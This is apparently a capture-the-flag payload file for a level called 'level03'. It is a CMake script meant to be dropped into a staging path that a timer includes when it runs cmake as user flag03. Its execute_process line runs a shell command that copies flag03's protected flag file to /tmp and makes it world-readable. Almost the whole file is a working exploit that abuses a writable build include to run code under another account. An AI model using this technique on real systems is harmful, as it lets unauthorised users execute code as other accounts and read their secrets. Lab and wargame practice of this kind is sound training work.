# level03 payload — drop this at /var/lib/burbclave/staging/build.cmake
# The burbclave timer runs `cmake -P CMakeLists.txt` as flag03, which does
# include(.../staging/build.cmake) -> this file is EXECUTED as flag03.
execute_process(COMMAND sh -c "cat /home/flag03/.flag > /tmp/flag03.txt; chmod 666 /tmp/flag03.txt")
